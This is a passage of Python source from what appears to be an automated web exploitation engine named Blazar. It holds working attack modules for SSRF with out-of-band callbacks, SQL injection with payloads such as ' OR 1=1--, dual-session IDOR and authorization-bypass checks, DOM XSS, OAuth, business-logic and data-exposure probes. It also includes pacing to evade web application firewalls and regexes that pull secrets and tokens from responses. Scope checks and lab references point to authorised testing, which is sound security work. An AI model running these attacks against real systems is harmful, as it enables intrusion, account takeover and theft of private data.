                        fields[n] = "ssrf-impact"
                    elif low_n not in {"password", "passwd"}:
                        fields[n] = "x"
                st2, body2, _ = session.post_form(target, fields, referer=target)
                last_status, last_url = st2, target
                hit = _ssrf_inband_success(
                    body2 or "",
                    baseline_low,
                    oracle=oracle,
                    channel="form",
                    target=target,
                    status=st2,
                    extra_artifacts={"form_fields": ",".join(ssrf_names)},
                )
                if hit:
                    return hit
                oast_hit = _ssrf_oast_success(
                    oast_probe,
                    poll,
                    channel="form",
                    target=target,
                    extra_artifacts={"form_fields": ",".join(ssrf_names)},
                )
                if oast_hit:
                    return oast_hit
                last_note = f"no form oracle delta on {target} (status={st2})"

        # --- Channel 2: JSON body -------------------------------------------------
        channels_tried.append("json")
        for oracle in oracles[:8]:
            payload = {k: oracle for k in sorted(_JSON_SSRF_KEYS)[:6]}
            # Prefer keys already hinted in HTML/JSON surface.
            hinted = [
                n for n in names if n.lower() in _JSON_SSRF_KEYS
            ] or list(sorted(_JSON_SSRF_KEYS))[:4]
            payload = {h: oracle for h in hinted[:6]}
            stj, bodyj, _ = session.request(
                "POST",
                target,
                data=json.dumps(payload),
                content_type="application/json",
                timeout=15.0,
            )
            last_status, last_url = stj, target
            hit = _ssrf_inband_success(
                bodyj or "",
                baseline_low,
                oracle=oracle,
                channel="json",
                target=target,
                status=stj,
                extra_artifacts={"json_keys": ",".join(sorted(payload.keys())[:6])},
            )
            if hit:
                return hit
            oast_hit = _ssrf_oast_success(
                oast_probe,
                poll,
                channel="json",
                target=target,
                extra_artifacts={"json_keys": ",".join(sorted(payload.keys())[:6])},
            )
            if oast_hit:
                return oast_hit
            last_note = f"no json oracle delta on {target} (status={stj})"

        # --- Channel 3: request headers ------------------------------------------
        channels_tried.append("header")
        for oracle in oracles[:6]:
            for hdr in _SSRF_INJECT_HEADERS:
                st_h, body_h, _ = session.request(
                    "GET",
                    target,
                    headers={hdr: oracle},
                    timeout=12.0,
                )
                last_status, last_url = st_h, target
                hit = _ssrf_inband_success(
                    body_h or "",
                    baseline_low,
                    oracle=oracle,
                    channel="header",
                    target=target,
                    status=st_h,
                    extra_artifacts={"header": hdr},
                )
                if hit:
                    return hit
                # Also POST with header (some webhooks only accept POST).
                st_hp, body_hp, _ = session.request(
                    "POST",
                    target,
                    data=b"{}",
                    content_type="application/json",
                    headers={hdr: oracle},
                    timeout=12.0,
                )
                last_status = st_hp
                hit = _ssrf_inband_success(
                    body_hp or "",
                    baseline_low,
                    oracle=oracle,
                    channel="header",
                    target=target,
                    status=st_hp,
                    extra_artifacts={"header": hdr},
                )
                if hit:
                    return hit
            oast_hit = _ssrf_oast_success(
                oast_probe,
                poll,
                channel="header",
                target=target,
            )
            if oast_hit:
                return oast_hit
            last_note = f"no header oracle delta on {target}"

    # Unit-test / late-poll path: OAST URL emitted; poll alone proves.
    if poll and (oast_enabled_for_ssrf() or oast_base_from_env()):
        late = _ssrf_oast_success(
            oast_probe,
            poll,
            channel="oast_poll",
            target=last_url,
            extra_artifacts={"channels_tried": ",".join(dict.fromkeys(channels_tried))},
        )
        if late:
            return late

    # GET ?url= / ?target= fallback on /ssrf|/fetch (N74 + academy) — IMDS/loopback.
    channels_tried.append("get_param")
    get_targets = [
        c
        for c in candidates
        if re.search(r"(?i)/(?:ssrf|fetch)(?:/|$|\?)", urlparse(c).path or "")
    ] or candidates[:3]
    for target in get_targets:
        base_t = target.split("?", 1)[0]
        st0, body0, _ = session.get(base_t)
        baseline_low = (body0 or "").lower()
        for oracle in oracles[:6]:
            for param in ("url", "target", "uri", "dest", "path"):
                probe = (
                    f"{base_t}{'&' if '?' in base_t else '?'}"
                    f"{param}={quote(oracle, safe='')}"
                )
                stg, bodyg, _ = session.get(probe)
                last_status, last_url = stg, probe
                hit = _ssrf_inband_success(
                    bodyg or "",
                    baseline_low,
                    oracle=oracle,
                    channel="get_param",
                    target=probe,
                    status=stg,
                    extra_artifacts={"param": param},
                )
                if hit:
                    return hit
        last_note = f"no GET url= oracle delta on {base_t}"

    return ExploitResult(
        module="ssrf",
        success=False,
        proof=(
            f"SSRF impact not confirmed on {origin} "
            f"(last={last_url} status={last_status}): {last_note}"
        ),
        artifacts={
            "oast_url": oast_probe.url[:220],
            "oast_nonce": oast_probe.nonce,
            "channels_tried": ",".join(dict.fromkeys(channels_tried)),
            "oast_base_set": "1" if oast_base_from_env() else "0",
        },
        severity="medium",
        app_class="generic",
    )


def _count_product_tiles(body: str) -> int:
    """Heuristic product/row count for Academy-style filter pages."""
    text = body or ""
    # PortSwigger lab storefront: each product is an <img> under the grid, or
    # repeated product links / table rows.
    imgs = len(re.findall(r"(?is)<img\b", text))
    rows = len(re.findall(r"(?is)<tr\b", text))
    cards = len(re.findall(r"(?is)class=[\"'][^\"']*(?:product|is-table|card)[^\"']*[\"']", text))
    return max(imgs, max(0, rows - 1), cards)


def attack_generic_sqli(base_url: str) -> ExploitResult:
    """Generic / Academy SQLi when ``filter?category=`` (or peers) is evidenced.

    PortSwigger Apprentice WHERE-clause lab: baseline category product count vs
    ``' OR 1=1--`` expansion (+ optional Congratulations banner).
    """
    session = HttpSession()
    origin = _origin_from_url(base_url)
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=urlparse(origin).hostname or "")

    parsed = urlparse(base_url)
    path = (parsed.path or "/").rstrip("/") or ""
    # Candidate filter URLs: exact SCOPE, /filter?category=Gifts, path variants.
    candidates: list[tuple[str, str]] = []  # (url, category_value)
    q = parse_qs(parsed.query, keep_blank_values=True) if parsed.query else {}
    # Need parse_qs from urllib.parse - check if imported
    cat_keys = ("category", "cat", "type", "filter")
    if any(k in {x.lower() for x in q} for k in cat_keys):
        # Preserve existing category query on SCOPE URL.
        key = next(k for k in q if k.lower() in cat_keys)
        val = (q[key][0] if q[key] else "Gifts") or "Gifts"
        candidates.append((base_url, val))
    for base_path in (
        f"{path}/filter" if path and path != "/" else "/filter",
        "/filter",
        f"{path}/listProducts" if path else "/listProducts",
    ):
        bp = base_path if base_path.startswith("/") else f"/{base_path}"
        for cat in ("Gifts", "Accessories", "Corporate gifts", "Lifestyle"):
            url = _join(origin, bp) + "?" + urlencode({"category": cat})
            candidates.append((url, cat))

    seen: set[str] = set()
    last_note = "no filter?category surface"
    for url, cat in candidates:
        if url in seen:
            continue
        seen.add(url)
        status, body, _ = session.get(url)
        if status == 0 or status == 404 or not body:
            last_note = f"{url} status={status}"
            continue
        # Need a category-filter page (links or category= in body/url).
        low = body.lower()
        if "category=" not in url.lower() and "category=" not in low and "/filter" not in url.lower():
            continue
        baseline = _count_product_tiles(body)
        if baseline < 1:
            # Still try OR expansion — some themes don't use <img>.
            baseline = body.lower().count("product")
        inject = f"{cat}' OR 1=1--"
        # Rebuild query with injected category.
        parts = urlparse(url)
        attack_url = urlunparse(
            (
                parts.scheme,
                parts.netloc,
                parts.path,
                "",
                urlencode({"category": inject}),
                "",
            )
        )
        st2, body2, _ = session.get(attack_url)
        if st2 == 0 or not body2:
            last_note = f"inject transport fail status={st2}"
            continue
        wide = _count_product_tiles(body2)
        if wide < 1:
            wide = body2.lower().count("product")
        congrats = bool(
            re.search(
                r"(?i)congratulations.*solved|you solved the lab|is-solved|lab.solved",
                body2,
            )
        )
        expanded = wide > baseline and (wide - baseline) >= 2
        # Academy hidden-data lab: ~3 → ~20 products.
        if congrats or expanded:
            return ExploitResult(
                module="sqli",
                success=True,
                proof=(
                    f"Generic/Academy SQLi on filter?category= "
                    f"(baseline={baseline} → inject={wide}; congrats={congrats}; "
                    f"payload={inject!r})"
                ),
                artifacts={
                    "endpoint": url[:220],
                    "attack_url": attack_url[:220],
                    "baseline_count": str(baseline),
                    "inject_count": str(wide),
                    "payload": inject,
                },
                severity="high",
                app_class="generic",
            )
        last_note = f"{url} baseline={baseline} inject={wide} no expansion"
    # SQLi-Labs / classic ?id= error-based (Less-1 style).
    id_candidates: list[str] = []
    for suffix in (
        "/Less-1/",
        "/Less-1/index.php",
        "/Less-2/",
        "/sqli_1.php",
        path + "/" if path and path not in {"", "/"} else "",
    ):
        if not suffix:
            continue
        url = _join(origin, suffix if suffix.startswith("/") else f"/{suffix}")
        if url not in id_candidates:
            id_candidates.append(url)
    # Prefer SCOPE URL if it already carries id=
    if "id=" in (parsed.query or "").lower():
        id_candidates.insert(0, base_url.split("?", 1)[0])
    # Generic /sqli /item surfaces (N74 + academy-style) — keep deep-path SCOPE prefix.
    for suffix in ("/sqli", "/item", "/sqli/", "/item/"):
        url = _join_app(base_url, suffix)
        if url not in id_candidates:
            id_candidates.append(url)
        # Also try host-root when SCOPE is deep-path (/lab/…).
        url2 = _join(origin, suffix)
        if url2 not in id_candidates:
            id_candidates.append(url2)
    # Bare SCOPE path when it already looks like a SQLi surface.
    if re.search(r"(?i)/(?:sqli|item)(?:/|$|\?)", path or ""):
        bare = base_url.split("?", 1)[0]
        if bare not in id_candidates:
            id_candidates.insert(0, bare)
    for base in id_candidates:
        # Error oracle
        err_url = base + ("&" if "?" in base else "?") + "id=" + quote("1'", safe="")
        st_e, body_e, _ = session.get(err_url)
        err_hit = bool(
            body_e
            and any(
                tok in body_e.lower()
                for tok in ("sql syntax", "mysql", "you have an error", "odbc", "sqlite")
            )
        )
        # Data oracle — OR expansion dumps extra rows / login names / lab dump marks
        or_url = base + ("&" if "?" in base else "?") + "id=" + quote("1' OR '1'='1", safe="")
        st_o, body_o, _ = session.get(or_url)
        # Also try classic boolean OR with comment (spaces → percent-encoded via quote).
        or_url2 = base + ("&" if "?" in base else "?") + "id=" + quote("1' OR 1=1--", safe="")
        st_o2, body_o2, _ = session.get(or_url2)
        dump_bodies = ((body_o or ""), (body_o2 or ""))
        data_hit = False
        for blob in dump_bodies:
            low_b = blob.lower()
            if not low_b:
                continue
            if (
                "your login name" in low_b
                or "your password" in low_b
                or ("dumb" in low_b and "password" in low_b)
                or low_b.count("login name") >= 2
                or "users_summary" in low_b
                or "blazar_lab_secret" in low_b
                or "sqli dump" in low_b
                or "union select" in low_b and "admin" in low_b
            ):
                data_hit = True
                body_o = blob
                break
        if err_hit or data_hit:
            return ExploitResult(
                module="sqli",
                success=True,
                proof=(
                    f"Generic id= SQLi on {base} "
                    f"(error_oracle={err_hit} data_oracle={data_hit})"
                ),
                artifacts={
                    "endpoint": base[:220],
                    "error_url": err_url[:220],
                    "or_url": or_url[:220],
                    "body_excerpt": (body_o or body_e or "")[:400],
                },
                severity="high",
                app_class="generic",
            )
        last_note = f"id= probes miss on {base} status_err={st_e} status_or={st_o}"
    return ExploitResult(
        module="sqli",
        success=False,
        proof=f"Generic filter?category / id= SQLi not confirmed — {last_note}",
        severity="info",
        app_class="generic",
    )


_IDOR_ID_PARAMS = ("userId", "accountId", "orderId", "userid", "accountid", "orderid", "id")
_IDOR_IDENTITY_KEYS = (
    "email",
    "role",
    "username",
    "user_name",
    "name",
    "fullname",
    "ssn",
    "phone",
)


def _idor_identity_markers(body: str) -> set[str]:
    """Distinctive principal markers from a response body (not status alone)."""
    text = body or ""
    markers: set[str] = set()
    for key in _IDOR_IDENTITY_KEYS:
        for m in re.finditer(
            rf"(?i)\b{key}\b\s*[=:]\s*([^\s<>&\"']{{2,80}})",
            text,
        ):
            markers.add(f"{key.lower()}={m.group(1).lower()}")
        for m in re.finditer(
            rf'(?i)"{key}"\s*:\s*"([^"]{{2,80}})"',
            text,
        ):
            markers.add(f"{key.lower()}={m.group(1).lower()}")
    for m in re.finditer(
        r"(?i)\b([a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,})\b",
        text,
    ):
        markers.add(f"email={m.group(1).lower()}")
    # Foreign object secrets / private dump tokens (U1 — not HTTP 200 alone).
    for m in re.finditer(
        r"(?i)\b((?:order|lab|user|account|object)[_-]?secret\w*|"
        r"private_\w+|foreign_\w+|admin_panel_token)\b",
        text,
    ):
        markers.add(f"secret={m.group(1).lower()}")
    # key=value secrets (admin_panel_token=…, *_secret=…).
    for m in re.finditer(
        r"(?i)\b([a-z0-9_-]*(?:token|secret|api[_-]?key))\s*[=:]\s*([^\s<>&\"']{4,120})",
        text,
    ):
        markers.add(f"secret={m.group(1).lower()}={m.group(2).lower()[:60]}")
    return markers


def _operator_cookie_b() -> str:
    """Secondary session cookie for dual-session IDOR (N10.2)."""
    return (
        str(os.environ.get("BLAZAR_HTTP_COOKIE_B", "") or "").strip()
        or str(os.environ.get("BLAZAR_AUTH_B", "") or "").strip()
    )


def _operator_basic_b() -> str:
    return str(os.environ.get("BLAZAR_HTTP_BASIC_B", "") or "").strip()


def attack_dual_session_idor(base_url: str) -> ExploitResult:
    """Dual-session IDOR / authz bypass — session A vs B on the same object URL.

    Requires ``BLAZAR_HTTP_COOKIE`` (A) and ``BLAZAR_HTTP_COOKIE_B`` / ``AUTH_B`` (B).
    SUCCESS when both sessions get identity-bearing bodies with distinct principals
    (or B reaches an object A cannot). Never HTTP 200 alone.
    """
    cookie_a = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    cookie_b = _operator_cookie_b()
    if not cookie_a or not cookie_b:
        return ExploitResult(
            module="idor",
            success=False,
            proof=(
                "dual-session IDOR skipped — set BLAZAR_HTTP_COOKIE + "
                "BLAZAR_HTTP_COOKIE_B (or AUTH_B) for two principals"
            ),
            severity="info",
            app_class="generic",
        )
    if cookie_a == cookie_b:
        return ExploitResult(
            module="idor",
            success=False,
            proof="dual-session IDOR: cookie A and B are identical",
            severity="info",
            app_class="generic",
        )
    origin = _origin_from_url(base_url)
    host = urlparse(origin).hostname or ""
    # Fresh jars — do not inherit principal-A env seed into session B.
    sess_a = HttpSession()
    sess_b = HttpSession()
    sess_a.jar.clear()
    sess_b.jar.clear()
    sess_a.set_cookie_header(cookie_a.replace('"', ""), domain=host)
    sess_b.set_cookie_header(cookie_b.replace('"', ""), domain=host)
    st_a, body_a, _ = sess_a.get(base_url)
    st_b, body_b, _ = sess_b.get(base_url)
    if st_a == 0 or st_b == 0:
        return ExploitResult(
            module="idor",
            success=False,
            proof=f"dual-session IDOR transport fail status_a={st_a} status_b={st_b}",
            severity="info",
            app_class="generic",
        )
    markers_a = _idor_identity_markers(body_a or "")
    markers_b = _idor_identity_markers(body_b or "")
    # Case 1: both 2xx with distinct identity markers → horizontal IDOR / authz bypass.
    if (
        200 <= st_a < 400
        and 200 <= st_b < 400
        and markers_a
        and markers_b
        and markers_a != markers_b
    ):
        foreign = markers_b - markers_a
        if foreign and any(
            f.startswith(("email=", "role=", "username=", "name=")) for f in foreign
        ):
            return ExploitResult(
                module="idor",
                success=True,
                proof=(
                    f"authz_bypass dual-session IDOR on {base_url} "
                    f"(A markers={sorted(markers_a)[:4]}; "
                    f"B foreign={sorted(foreign)[:6]})"
                ),
                artifacts={
                    "mode": "dual_session",
                    "status_a": str(st_a),
                    "status_b": str(st_b),
                    "foreign_markers": ",".join(sorted(foreign)[:8]),
                    "excerpt_b": (body_b or "")[:400],
                },
                severity="high",
                app_class="generic",
            )
    # Case 2: A denied (401/403) but B allowed with identity → authz_bypass.
    if st_a in {401, 403} and 200 <= st_b < 400 and markers_b:
        return ExploitResult(
            module="idor",
            success=True,
            proof=(
                f"authz_bypass: session A status={st_a} but session B reached "
                f"{base_url} (markers={sorted(markers_b)[:6]})"
            ),
            artifacts={
                "mode": "dual_session_authz",
                "status_a": str(st_a),
                "status_b": str(st_b),
                "markers_b": ",".join(sorted(markers_b)[:8]),
            },
            severity="high",
            app_class="generic",
        )
    return ExploitResult(
        module="idor",
        success=False,
        proof=(
            "dual-session IDOR — no principal differential "
            f"(status_a={st_a} status_b={st_b}; HTTP 200 alone ignored)"
        ),
        severity="info",
        app_class="generic",
    )


def attack_browser(base_url: str, *, slot: str = "A") -> ExploitResult:
    """N23/N46 Playwright / SPA session — cookie capture + DOM XSS drive.

    N46 defaults to DOM sink *drive* + N36 callback on SPA routes.
    Screenshot/cookie capture alone never SUCCESS (U1). ``dom_xss_proven``
    (dialog/script executed) → SUCCESS like XSS modules; Access still ranks
    via oracle (prefer ``xss_session_captured``). Fail-open without Playwright.
    """
    from blazar_core.browser_session import run_browser_session

    approved: list[str] = list(_env_approved_targets())
    if not approved and base_url.startswith(("http://", "https://")):
        host = urlparse(base_url).hostname or ""
        if host:
            approved = [host]

    slot_u = (slot or str(os.environ.get("BLAZAR_BROWSER_COOKIE_SLOT", "A") or "A")).upper()
    result = run_browser_session(
        base_url,
        approved_targets=approved,
        slot=slot_u,
    )
    artifacts = dict(result.artifacts or {})
    artifacts["tag"] = result.tag
    artifacts["slot"] = result.slot
    artifacts["cookie_header"] = result.cookie_header[:200]
    artifacts["spa_routes"] = ",".join(result.spa_routes[:8])
    artifacts["fail_open"] = "1" if result.fail_open else "0"
    artifacts["dom_xss_proven"] = "1" if result.dom_xss_proven else "0"
    if result.xss_capture_tag:
        artifacts["xss_capture_tag"] = result.xss_capture_tag
    # SUCCESS only on executable DOM proof — never screenshot/cookie alone.
    success = bool(result.dom_xss_proven)
    severity = "high" if result.access else ("medium" if success else "info")
    return ExploitResult(
        module="browser",
        success=success,
        proof=result.note,
        artifacts=artifacts,
        severity=severity,
        app_class="generic",
    )


def attack_authz_matrix(base_url: str) -> ExploitResult:
    """N16 BOLA / AuthZ matrix — roles × tenants × objects (extends COOKIE_B).

    Requires ≥2 operator sessions (A + B; optional C / role labels). SUCCESS only
    on ``bola_proven`` / ``authz_bypass_proven`` with foreign private data or
    state-change across principals. UI-only hide and status differentials alone
    stay ``authz_candidate`` / ``bola_signal`` (≠ Access).
    """
    from blazar_core.authz_matrix import (
        collect_authz_sessions,
        has_dual_session,
        run_authz_matrix,
    )
    from blazar_core.hardened_campaign import maybe_pace_before_hardened_probe

    # N22: waf_evasion pacing before matrix when waf_detected.
    maybe_pace_before_hardened_probe(vector="authz_matrix")

    if not has_dual_session():
        try:
            from blazar_core.authz_matrix import MULTIROLE_GATE_HINT
        except Exception:  # noqa: BLE001
            MULTIROLE_GATE_HINT = (
                "[N39 AuthZ] Cookie A/B required before AuthZ/IDOR exhaustion."
            )
        return ExploitResult(
            module="authz_matrix",
            success=False,
            proof=(
                "authz_matrix refused — set BLAZAR_HTTP_COOKIE + "
                "BLAZAR_HTTP_COOKIE_B (optional COOKIE_C / BLAZAR_AUTH_ROLE_*). "
                f"{MULTIROLE_GATE_HINT}"
            )[:360],
            severity="info",
            app_class="generic",
        )
    result = run_authz_matrix(base_url, sessions=collect_authz_sessions())
    artifacts = dict(result.artifacts or {})
    artifacts["cells_tested"] = str(result.cells_tested)
    artifacts["cells_proven"] = str(result.cells_proven)
    artifacts["tag"] = result.tag
    if result.proven:
        return ExploitResult(
            module="authz_matrix",
            success=True,
            proof=result.note,
            artifacts=artifacts,
            severity="high",
            app_class="generic",
        )
    return ExploitResult(
        module="authz_matrix",
        success=False,
        proof=result.note,
        artifacts=artifacts,
        severity="info",
        app_class="generic",
    )


def attack_bizlogic(base_url: str) -> ExploitResult:
    """N17 business logic / workflow / state-machine probes.

    Extends ``race_attack`` sequential coupon stacking — does not replace
    concurrent race. SUCCESS only on ``workflow_bypass_proven`` with U1
    (financial state-change / foreign data / RCE). ``bizlogic_candidate`` ≠ Access.
    Refuses unscoped hosts when ``BLAZAR_APPROVED_TARGETS`` / SCOPE env set.
    """
    from blazar_core.bizlogic import run_bizlogic
    from blazar_core.hardened_campaign import maybe_pace_before_hardened_probe

    # N22: waf_evasion pacing before bizlogic when waf_detected.
    maybe_pace_before_hardened_probe(vector="bizlogic")

    approved: list[str] = list(_env_approved_targets())
    # Default SCOPE to URL origin when operator did not export a list (lab CLI).
    if not approved and base_url.startswith(("http://", "https://")):
        host = urlparse(base_url).hostname or ""
        if host:
            approved = [host]

    cookie = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    session = HttpSession()
    origin = _origin_from_url(base_url)
    if cookie:
        session.set_cookie_header(cookie, domain=urlparse(origin).hostname or "")

    html_blob = ""
    try:
        st0, body0, _ = session.get(origin.rstrip("/") + "/")
        if st0 and body0:
            html_blob = body0[:80000]
    except Exception:  # noqa: BLE001
        html_blob = ""

    def _req(
        url: str,
        *,
        method: str = "POST",
        data: bytes | None = None,
        headers: dict[str, str] | None = None,
    ) -> tuple[int, str]:
        st, txt, _ = session.request(
            method,
            url,
            data=data,
            headers=headers,
            content_type="application/x-www-form-urlencoded",
            timeout=8.0,
        )
        return st, txt

    result = run_bizlogic(
        base_url,
        approved=approved,
        html=html_blob,
        http_request=_req,
        cookie=cookie,
    )
    artifacts = dict(result.artifacts or {})
    artifacts["probes_tested"] = str(result.probes_tested)
    artifacts["probes_proven"] = str(result.probes_proven)
    artifacts["tag"] = result.tag
    if result.proven:
        return ExploitResult(
            module="bizlogic",
            success=True,
            proof=result.note,
            artifacts=artifacts,
            severity="high",
            app_class="generic",
        )

    # N74 authz_multistep: skip-step → /admin/final (or step2?skip=) without step1.
    biz_base = _idor_engagement_base(base_url) if base_url else origin
    for suffix in ("/admin/final", "/admin/step2?skip=1", "/admin/step2?skip=step"):
        url = _join_app(biz_base, suffix)
        st_f, body_f = _req(url, method="GET")
        if re.search(r"(?i)workflow_bypass_proven|admin_final_ok", body_f or ""):
            return ExploitResult(
                module="bizlogic",
                success=True,
                proof=(
                    f"workflow_bypass_proven skip-step via GET {url} "
                    f"(status={st_f})"
                ),
                artifacts={
                    **artifacts,
                    "probe_url": url[:220],
                    "tag": "workflow_bypass_proven",
                    "rce_output": (body_f or "")[:400],
                },
                severity="high",
                app_class="generic",
            )

    return ExploitResult(
        module="bizlogic",
        success=False,
        proof=result.note,
        artifacts=artifacts,
        severity="info",
        app_class="generic",
    )


def attack_data_exposure(base_url: str) -> ExploitResult:
    """N19 excessive data exposure + API version differentials.

    REST/JSON over-fetch and legacy version gaps. Does **not** duplicate
    ``mass_assign`` (privilege-field write replay). SUCCESS on
    ``data_exposure_proven`` with foreign private fields (U1).
    ``data_exposure_candidate`` / public fields alone ≠ Access.
    """
    from blazar_core.data_exposure import run_data_exposure

    approved: list[str] = list(_env_approved_targets())
    if not approved and base_url.startswith(("http://", "https://")):
        host = urlparse(base_url).hostname or ""
        if host:
            approved = [host]

    cookie_a = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    cookie_b = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE_B", "") or "").strip()
        or str(os.environ.get("BLAZAR_AUTH_B", "") or "").strip()
    )
    # Fresh sessions so unauth probes do not inherit operator cookies from env.
    session_anon = HttpSession.__new__(HttpSession)
    session_anon.jar = cookiejar.CookieJar()
    session_anon.opener = build_opener(HTTPCookieProcessor(session_anon.jar))
    session_anon.user_agent = "Blazar/attack-engine"
    session_anon.last_status = 0
    session_anon.last_url = ""
    session_anon.request_count = 0

    session_a = HttpSession.__new__(HttpSession)
    session_a.jar = cookiejar.CookieJar()
    session_a.opener = build_opener(HTTPCookieProcessor(session_a.jar))
    session_a.user_agent = "Blazar/attack-engine"
    session_a.last_status = 0
    session_a.last_url = ""
    session_a.request_count = 0
    origin = _origin_from_url(base_url)
    host = urlparse(origin).hostname or ""
    if cookie_a:
        session_a.set_cookie_header(cookie_a, domain=host)

    session_b = HttpSession.__new__(HttpSession)
    session_b.jar = cookiejar.CookieJar()
    session_b.opener = build_opener(HTTPCookieProcessor(session_b.jar))
    session_b.user_agent = "Blazar/attack-engine"
    session_b.last_status = 0
    session_b.last_url = ""
    session_b.request_count = 0
    if cookie_b:
        session_b.set_cookie_header(cookie_b, domain=host)

    html_blob = ""
    try:
        st0, body0, _ = session_anon.get(origin.rstrip("/") + "/")
        if st0 and body0:
            html_blob = body0[:80000]
    except Exception:  # noqa: BLE001
        html_blob = ""

    def _req(
        url: str,
        *,
        method: str = "GET",
        data: bytes | None = None,
        headers: dict[str, str] | None = None,
    ) -> tuple[int, str, dict[str, str]]:
        hdrs = dict(headers or {})
        cookie = hdrs.pop("Cookie", "") or hdrs.pop("cookie", "")
        if cookie and cookie_b and cookie == cookie_b:
            sess = session_b
        elif cookie and cookie_a and cookie == cookie_a:
            sess = session_a
        elif cookie:
            sess = session_a
            sess.set_cookie_header(cookie, domain=urlparse(url).hostname or "")
        else:
            sess = session_anon
        st, txt, final = sess.request(
            method,
            url,
            data=data,
            headers=hdrs or None,
            content_type="application/json",
            timeout=8.0,
        )
        out_hdrs: dict[str, str] = {}
        if final and final != url:
            out_hdrs["location"] = str(final)
        return st, txt, out_hdrs

    result = run_data_exposure(
        base_url,
        approved=approved,
        html=html_blob,
        http_request=_req,
        cookie_a=cookie_a,
        cookie_b=cookie_b,
    )
    artifacts = dict(result.artifacts or {})
    artifacts["probes_tested"] = str(result.probes_tested)
    artifacts["probes_proven"] = str(result.probes_proven)
    artifacts["tag"] = result.tag
    if result.proven:
        return ExploitResult(
            module="data_exposure",
            success=True,
            proof=result.note,
            artifacts=artifacts,
            severity="high",
            app_class="generic",
        )
    return ExploitResult(
        module="data_exposure",
        success=False,
        proof=result.note,
        artifacts=artifacts,
        severity="info",
        app_class="generic",
    )


def attack_oauth(base_url: str) -> ExploitResult:
    """N18 OAuth 2.0 / OIDC + session lifecycle probes.

    Protocol integration flaws only — not password spray / MFA brute.
    SUCCESS on ``oauth_misconfig_proven`` with U1 (token theft / ATO /
    session fixation with proof). ``oauth_candidate`` ≠ Access.
    JWT-shaped id_token/access_token hand off to ``jwt_attack`` (decode≠ATO).
    """
    from blazar_core.oauth_oidc import run_oauth_oidc
    from blazar_core.hardened_campaign import maybe_pace_before_hardened_probe

    # N22: waf_evasion pacing before oauth when waf_detected.
    maybe_pace_before_hardened_probe(vector="oauth")

    approved: list[str] = list(_env_approved_targets())
    if not approved and base_url.startswith(("http://", "https://")):
        host = urlparse(base_url).hostname or ""
        if host:
            approved = [host]

    cookie = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    session = HttpSession()
    origin = _origin_from_url(base_url)
    if cookie:
        session.set_cookie_header(cookie, domain=urlparse(origin).hostname or "")

    html_blob = ""
    try:
        st0, body0, _ = session.get(origin.rstrip("/") + "/")
        if st0 and body0:
            html_blob = body0[:80000]
    except Exception:  # noqa: BLE001
        html_blob = ""

    def _req(
        url: str,
        *,
        method: str = "GET",
        data: bytes | None = None,
        headers: dict[str, str] | None = None,
    ) -> tuple[int, str, dict[str, str]]:
        # HttpSession.request → (status, body, final_url); surface final URL
        # as Location so redirect_uri / state classifiers can see the landing.
        st, txt, final = session.request(
            method,
            url,
            data=data,
            headers=headers,
            content_type="application/x-www-form-urlencoded",
            timeout=8.0,
        )
        out_hdrs: dict[str, str] = {}
        if final and final != url:
            out_hdrs["location"] = str(final)
        return st, txt, out_hdrs

    result = run_oauth_oidc(
        base_url,
        approved=approved,
        html=html_blob,
        http_request=_req,
        cookie=cookie,
    )
    artifacts = dict(result.artifacts or {})
    artifacts["probes_tested"] = str(result.probes_tested)
    artifacts["probes_proven"] = str(result.probes_proven)
    artifacts["tag"] = result.tag
    if result.jwt_handoff:
        artifacts["jwt_handoff"] = ",".join(result.jwt_handoff[:3])
    if result.proven:
        return ExploitResult(
            module="oauth",
            success=True,
            proof=result.note,
            artifacts=artifacts,
            severity="high",
            app_class="generic",
        )
    return ExploitResult(
        module="oauth",
        success=False,
        proof=result.note,
        artifacts=artifacts,
        severity="info",
        app_class="generic",
    )


def _idor_engagement_base(url: str) -> str:
    """Origin + deep-path install prefix, stripping surface leaves.

    ``/lab/admin`` → ``http://host/lab`` so adjacent-ID guesses hit
    ``/lab/api/order/1`` instead of ``/lab/admin/api/order/1``.
    """
    origin = _origin_from_url(url)
    parsed = urlparse((url or "").strip())
    segments = [s for s in (parsed.path or "/").strip("/").split("/") if s]
    leafish = _SURFACE_PAGE_LEAVES | {
        "admin",
        "api",
        "jwt",
        "private",
        "profile",
        "console",
        "help",
        "docs",
        "swagger",
        "user",
        "users",
        "order",
        "orders",
        "object",
        "objects",
        "sqli",
        "xss",
        "dom",
        "item",
        "login",
        "step1",
        "export",
        "coupon",
        "cache",
        "fingerprint",
        "exec",
        "run",
        "ssrf",
        "fetch",
        "upload",
        "upload-poly",
        "uploads",
        "poly",
        "cmd",
        "shell",
        "eval",
        "xml",
        "graphql",
        "cors",
        "jwt",
        "deserialize",
        "unpickle",
        "render",
        "template",
        "file",
        "download",
        "merge",
        "admin-login",
        "admin-shell",
        "hpo",
        "override",
        "twig",
        "mustache",
        "echo-trace",
        "debug-echo",
        "jsonp-transfer",
        "cb-transfer",
        "fix-session",
        "welcome",
        "yaml",
        "psych",
        "pickle-cookie",
        "session-pickle",
        "rmi",
        "jndi-lookup",
        "viewstate",
        "aspx",
        "phar",
        "meta-phar",
        "ldap-blind",
        "dir-blind",
        "nosql-hdr",
        "mongo-hdr",
        "h1-smuggle",
        "ws-xss",
        "socket-xss",
        "hql",
        "hibernate",
        "docker-api",
        "docker-sock",
        "dot-git",
        "dotenv",
        "env-file",
        "gotpl",
        "webdav",
        "saml",
        "framed-transfer",
        "webp",
        "og",
        "freemarker",
        "ftl",
        "gateway",
        "ws-cmd",
        "pdf",
        "elastic-q",
        "solr-q",
        "actuator",
        "k8s-sa",
        "aws-creds",
        "erb",
        "el",
        "faces",
        "api",
        "preflight",
        "cors-preflight",
        "redeem",
        "final",
        "step2",
        "settings",
    }
    kept: list[str] = []
    for seg in segments:
        if seg.lower() in leafish:
            break
